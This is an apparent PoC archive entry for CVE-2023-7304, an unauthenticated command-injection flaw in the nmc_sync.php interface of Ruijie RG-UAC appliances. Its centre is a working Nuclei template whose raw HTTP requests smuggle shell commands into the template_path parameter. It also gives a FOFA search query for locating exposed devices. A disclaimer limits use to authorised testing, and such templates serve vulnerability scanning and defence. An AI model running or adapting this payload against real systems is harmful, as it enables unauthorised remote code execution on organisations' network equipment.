---
title: 'ruijie-nmc-sync-rce: Ruijie RG-UAC nmc_sync.php - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ruijie
product: Ruijie RG-UAC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-nmc-sync-rce.yaml
biupoc_url: https://poc.biu.life/ti/bfdg7uRcKirKQK_5PHNaP37EAJhKTizRujBdxkcc0yfbiHn1TmZklN7NUBz7T46viGFpVyB3WmgVJ-nPL6ofpJzBAtHCUxh-HoPb6tE3B8C5tiyJDwpcHA
references:
- https://www.vulncheck.com/advisories/ruijie-rg-uac-nmc-sync-php-command-injection
- https://nvd.nist.gov/vuln/detail/CVE-2023-7304
- https://github.com/advisories/GHSA-f7f9-7865-53wh
- https://cn-sec.com/archives/2284248.html
- https://s4e.io/tools/ruijie-rg-uac-remote-code-execution
- https://cve.imfht.com/detail/CVE-2023-7304
- https://blog.csdn.net/weixin_43567873/article/details/136565309
- https://app.opencve.io/cve/CVE-2023-7304
---

# ruijie-nmc-sync-rce: Ruijie RG-UAC nmc_sync.php - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bfdg7uRcKirKQK_5PHNaP37EAJhKTizRujBdxkcc0yfbiHn1TmZklN7NUBz7T46viGFpVyB3WmgVJ-nPL6ofpJzBAtHCUxh-HoPb6tE3B8C5tiyJDwpcHA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie RG-UAC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a command execution vulnerability in the nmc_sync.php interface of Ruijie's RG-UAC unified online behavior management and audit system. An unauthenticated attacker can execute arbitrary commands to control server permissions.

## PoC

```yaml
id: ruijie-nmc-sync-rce

info:
  name: Ruijie RG-UAC nmc_sync.php - Remote Code Execution
  author: DhiyaneshDk
  severity: critical
  description: |
    There is a command execution vulnerability in the nmc_sync.php interface of Ruijie's RG-UAC unified online behavior management and audit system. An unauthenticated attacker can execute arbitrary commands to control server permissions.
  reference:
    - https://github.com/xinyisleep/pocscan/blob/main/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7_EG%E6%98%93%E7%BD%91%E5%85%B3_%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F_%E5%89%8D%E5%8F%B0RCE.py
  classification:
    cpe: cpe:2.3:h:ruijie:rg-uac:*:*:*:*:*:*:*:*
    cwe-id: CWE-78
  metadata:
    verified: true
    max-request: 3
    fofa-query: title="RG-UAC登录页面" && body="admin"
    product: rg-uac
    vendor: ruijie
  tags: rg-uac,file-upload,intrusive,ruijie,vuln

variables:
  random_str: "{{rand_base(6)}}"
  match_str: "{{md5(random_str)}}"

http:
  - raw:
      - |
        GET /view/systemConfig/management/nmc_sync.php?center_ip=127.0.0.1&template_path=|echo+{{match_str}}+>+{{random_str}}.txt|cat HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /view/systemConfig/management/{{random_str}}.txt HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /view/systemConfig/management/nmc_sync.php?center_ip=127.0.0.1&template_path=|rm+{{random_str}}.txt|cat HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && status_code_2 == 200"
          - "contains(body_2, '{{match_str}}')"
        condition: and
# digest: 4b0a00483046022100dd9a471f55804f97090429b8c6133c41ebe05db4b5ba62a6f6aa9e0f63dbfa4d022100f4d0e545b442fcb4b238cded8f4f735e1b04782e0ae29939ce1a4812f1a3a166:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-nmc-sync-rce-ruijie-rg-uac-nmc-sync-php-remote-code-execution.yaml`](../../pocs/2025/2025_ruijie-nmc-sync-rce-ruijie-rg-uac-nmc-sync-php-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-nmc-sync-rce.yaml
- https://www.vulncheck.com/advisories/ruijie-rg-uac-nmc-sync-php-command-injection
- https://nvd.nist.gov/vuln/detail/CVE-2023-7304
- https://github.com/advisories/GHSA-f7f9-7865-53wh
- https://cn-sec.com/archives/2284248.html
- https://s4e.io/tools/ruijie-rg-uac-remote-code-execution
- https://cve.imfht.com/detail/CVE-2023-7304
- https://blog.csdn.net/weixin_43567873/article/details/136565309
- https://app.opencve.io/cve/CVE-2023-7304
